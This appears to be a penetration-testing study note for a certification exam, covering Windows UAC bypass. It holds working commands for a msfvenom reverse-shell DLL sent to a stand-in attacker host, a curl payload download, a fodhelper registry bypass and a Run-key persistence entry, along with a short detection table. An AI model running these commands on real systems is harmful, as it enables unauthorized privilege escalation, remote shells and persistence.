---
tags:
  - cpts
  - penetration-testing
  - uac-bypass
date: "2023-10-18"
status: complete
difficulty: intermediate

# User Account Control (UAC) Bypass

> **🎯 Objective:** Understand and exploit UAC bypass techniques to gain elevated privileges without user consent prompts.

---

## 📋 Overview

User Account Control (UAC) provides consent prompts for elevated activities but is not a security boundary. With Admin Approval Mode (AAM), admin users receive two tokens - standard and privileged. Techniques such as auto-elevating binaries and DLL hijacking can be used to gain elevated privileges without UAC prompts.

**Key Concepts:**
- User Account Control (UAC)
- Admin Approval Mode (AAM)
- Auto-Elevating Binaries
- DLL Hijacking

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
# Check if UAC is enabled and its level
REG QUERY HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System\ /v EnableLUA
REG QUERY HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System\ /v ConsentPromptBehaviorAdmin

# Examine PATH variable for writable directories
cmd /c echo %PATH%
```

### Service-Specific Enumeration
```bash
# Check Windows version and build number
[environment]::OSVersion.Version
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| UAC is enabled but set to "Elevate without prompting" (ConsentPromptBehaviorAdmin = 0x0) | High risk of privilege escalation via auto-elevating binaries and DLL hijacking | Critical |
| Auto-elevating binary present in PATH with missing dependencies | Potential for DLL hijacking attack | High |

### Misconfiguration Checklist
- [ ] UAC is set to "Elevate without prompting"
- [ ] Auto-elevating binary exists with missing DLLs
- [ ] User-writable directories in PATH

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: DLL Hijacking via SystemPropertiesAdvanced.exe (UACME #54)
```bash
# Generate malicious DLL for reverse shell
msfvenom -p windows/shell_reverse_tcp LHOST=ATTACK_IP LPORT=8443 -f dll > srrstr.dll

# Host the DLL on a web server
sudo python3 -m http.server 8080

# Download and place DLL in user-writable PATH location
curl http://ATTACK_IP:8080/srrstr.dll -O "C:\Users\sarah\AppData\Local\Microsoft\WindowsApps\srrstr.dll"

# Execute UAC bypass
taskkill /PID [rundll32_PID] /F
C:\Windows\SysWOW64\SystemPropertiesAdvanced.exe

# Verify elevated privileges in reverse shell
whoami /priv
```

### Attack Vector 2: Registry-Based Bypass (fodhelper.exe)
```cmd
# Add registry keys for bypass
REG ADD HKCU\Software\Classes\ms-settings\Shell\Open\command /d "cmd.exe" /f
REG ADD HKCU\Software\Classes\ms-settings\Shell\Open\command /v DelegateExecute /t REG_SZ /f

# Execute the bypass
fodhelper.exe
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Verify elevated privileges in reverse shell
whoami /priv
```

### Persistence & Lateral Movement
```cmd
# Add registry keys for persistence
REG ADD HKLM\Software\Microsoft\Windows\CurrentVersion\Run /v "Persistence" /t REG_SZ /d "C:\path\to\malware.exe"
```

---

## 🗺️ Exam Mental Model

```text
UAC Bypass -> Auto-Elevating Binaries -> DLL Hijacking -> Registry-Based Bypasses
```

> [!SUCCESS] UAC Rule of Thumb
> Always check for auto-elevating binaries and writable directories in PATH.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| DLL hijacking via SystemPropertiesAdvanced.exe | Monitor unusual DLL loads from user-writable paths | Set UAC to "Always notify" (ConsentPromptBehaviorAdmin = 0x2) |
| Registry-based bypasses | Detect registry modifications in HKCU\Software\Classes | Implement Application Control policies |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. **UAC is not a security boundary** - it's a convenience feature.
> 2. **Admin Approval Mode (AAM)** creates dual-token scenarios for admin users.
> 3. **Auto-elevating binaries** can be exploited via DLL hijacking.
> 4. **PATH manipulation** enables user-controlled DLL loading.
> 5. **Multiple bypass techniques** exist for different Windows versions.

---

## 🔗 Related Topics

- [[UAC Configuration]]
- [[Privilege Escalation Techniques]]
- [[Windows Security Hardening]]

---

## 🧪 Practice

- [ ] HTB Room: UAC Bypass Lab
- [ ] CTF Challenge: DLL Hijacking Exercise
- [ ] Reproduce exploit manually without tools